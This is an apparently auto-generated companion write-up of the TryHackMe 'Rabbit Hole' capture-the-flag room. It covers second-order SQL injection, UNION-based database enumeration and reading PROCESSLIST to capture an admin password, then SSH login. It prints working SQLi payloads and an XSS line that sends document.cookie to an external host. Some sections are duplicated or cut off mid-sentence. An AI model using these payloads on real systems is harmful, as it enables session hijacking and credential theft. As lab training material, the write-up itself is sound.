# Rabbit Hole

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-385D0846F08ED59C`
> Repository: Elyasuuuuu/write-up
> Original path: TryHackMe/rabbit-hole.md
> Source: https://github.com/Elyasuuuuu/write-up/blob/601933df3314a85d7fd873102befe0d8d300a458/TryHackMe/rabbit-hole.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** TryHackMe
**Difficulty:** 

## Description

"It's easy to fall into rabbit holes."* This room lives up to its name: many deliberate dead ends surround a single, elegant exploitation path. Objectives: Escalate from web application access to SSH as admin Retrieve the flag on the target system

## Concept

"It's easy to fall into rabbit holes."* This room lives up to its name: many deliberate dead ends surround a single, elegant exploitation path. Objectives: Escalate from web application access to SSH as admin Retrieve the flag on the target system

## Objective

Reproduce the documented solution for Rabbit Hole and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Reconnaissance
- Nmap
- Dead end #1 — XSS / cookie theft
- Breakthrough — Second-order SQL injection

## Tools

nmap, gobuster, feroxbuster, curl, python

## Phases

### recon: Reconnaissance

Deploy the machine, note the IP, and optionally add it to /etc/hosts:

```bash
echo " rabbithole.thm" | sudo tee -a /etc/hosts
```

### analysis: Nmap

A full port scan identifies exposed services: Typical findings: Port 22 — OpenSSH Port 80 — Apache + PHP recruitment site Directory brute-force (gobuster, feroxbuster) does not reveal hidden folders. The application exposes: / — homepage /register.php — account creation /login.php — authentication The login page hints that *"anti-bruteforce measures are implemented with database queries"*. Each login attempt takes ~5 seconds — consistent with a SLEEP(5) in SQL.

```bash
nmap -sC -sV -p-
```

**Expected:** reveal hidden folders.

### analysis: Dead end #1 — XSS / cookie theft

The username is reflected on the page, tempting a stored XSS payload: This works for your own session but never fires for admin — likely automated login via curl, not a browser.

Documented artifact:
new Image().src="http:///?c="+document.cookie;

### exploitation: Breakthrough — Second-order SQL injection

Register a username containing a double quote, e.g. test"user: Registration/login → no error Homepage (last logins table) → MariaDB syntax error Second-order SQLi: the payload is stored safely at registration (prepared statements on login), but executed unsafely when the app builds a query from stored usernames for the dashboard. Workflow for each test: 1. Register with payload as username 2. Login with same username 3. Read response on /

**Expected:** SQLSTATE[42000]: Syntax error ... near 'test"user" ORDER BY login_time DESC LIMIT 0,5'

### enumeration: UNION-based enumeration

Determine column count: → Two columns; the second is displayed in the table. Standard enumeration:

Documented artifact:
" UNION SELECT 1,2 -- -

### enumeration: UNION-based enumeration (command 2)

Determine column count: → Two columns; the second is displayed in the table. Standard enumeration:

Documented artifact:
" UNION SELECT 1,database() -- -
→ web

" UNION SELECT 1,group_concat(table_name) FROM information_schema.tables WHERE table_schema='web' -- -
→ users,logins

" UNION SELECT 1,group_concat(column_name) FROM information_schema.columns WHERE table_schema='web' AND table_name='users' -- -
→ id,username,password,group

### exfiltration: Dead end #3 — Hash dump

Output is truncated to 16 characters — a full MD5 hash is 32 chars. Partial reads with SUBSTRING recover the admin hash, but it does not crack with rockyou. Users foo and bar have crackable hashes mapping to obvious passwords — intentional rabbit holes. SSH with those credentials fails. Other dead ends: Updating admin hash in DB → web login works, no flag Table logins → only username + timestamp Cracking admin hash → not feasible

Documented artifact:
" UNION SELECT 1,password FROM web.users -- -

**Expected:** Output is truncated to 16 characters — a full MD5 hash is 32 chars.

### analysis: PROCESSLIST — capturing the admin password

The login query (simplified): The password is passed in plaintext to MySQL, which applies md5(). During the 5-second SLEEP, the active query remains visible in: Payload to read running queries: Refresh the homepage while admin logs in to capture a query like: Manual timing: create multiple users with MID()/SUBSTRING on different 16-char blocks of INFO, fix distinct PHPSESSID per account, log all in, and refresh until admin's login appears. Automated approach: multi-threaded Python script (see ja

```php
$stmt = $pdo->prepare('SELECT * from users where (username= ? and password=<REDACTED_SECRET> ) UNION ALL SELECT null,null,null,SLEEP(5) LIMIT 2');
$stmt->execute([$_POST['username'], $_POST['password']]);
```

### analysis: PROCESSLIST — capturing the admin password (command 2)

The login query (simplified): The password is passed in plaintext to MySQL, which applies md5(). During the 5-second SLEEP, the active query remains visible in: Payload to read running queries: Refresh the homepage while admin logs in to capture a query like: Manual timing: create multiple users with MID()/SUBSTRING on different 16-char blocks of INFO, fix distinct PHPSESSID per account, log all in, and refresh until admin's login appears. Automated approach: multi-threaded Python script (see ja

Documented artifact:
information_schema.PROCESSLIST

### analysis: PROCESSLIST — capturing the admin password (command 3)

The login query (simplified): The password is passed in plaintext to MySQL, which applies md5(). During the 5-second SLEEP, the active query remains visible in: Payload to read running queries: Refresh the homepage while admin logs in to capture a query like: Manual timing: create multiple users with MID()/SUBSTRING on different 16-char blocks of INFO, fix distinct PHPSESSID per account, log all in, and refresh until admin's login appears. Automated approach: multi-threaded Python script (see ja

Documented artifact:
" UNION SELECT 1,INFO FROM information_schema.PROCESSLIST WHERE INFO NOT LIKE '%info%' -- -

### analysis: SSH access

Bonus: sudo -l shows admin can escalate further; PHP source lives under /root/sqlinception/web/.

```bash
ssh admin@
# Password: <REDACTED_SECRET> from PROCESSLIST — complete the room]
cat ~/flag.txt
```

**Expected:** shows admin can escalate further; PHP source lives under /root/sqlinception/web/.

## Failed Approaches / Negative Results

- These notes were written with AI assistance for English clarity. Attack paths and commands reflect my own work on the room.
- Updating admin hash in DB → web login works, no flag
- Table logins → only username + timestamp
- Cracking admin hash → not feasible

## Lessons Learned

- Do not follow every white rabbit — focus on where unsanitized data is read back from the database.

## Source

- Repository: `Elyasuuuuu/write-up`
- Path: `TryHackMe/rabbit-hole.md`
- Commit: `601933df3314a85d7fd873102befe0d8d300a458`
- URL: https://github.com/Elyasuuuuu/write-up/blob/601933df3314a85d7fd873102befe0d8d300a458/TryHackMe/rabbit-hole.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
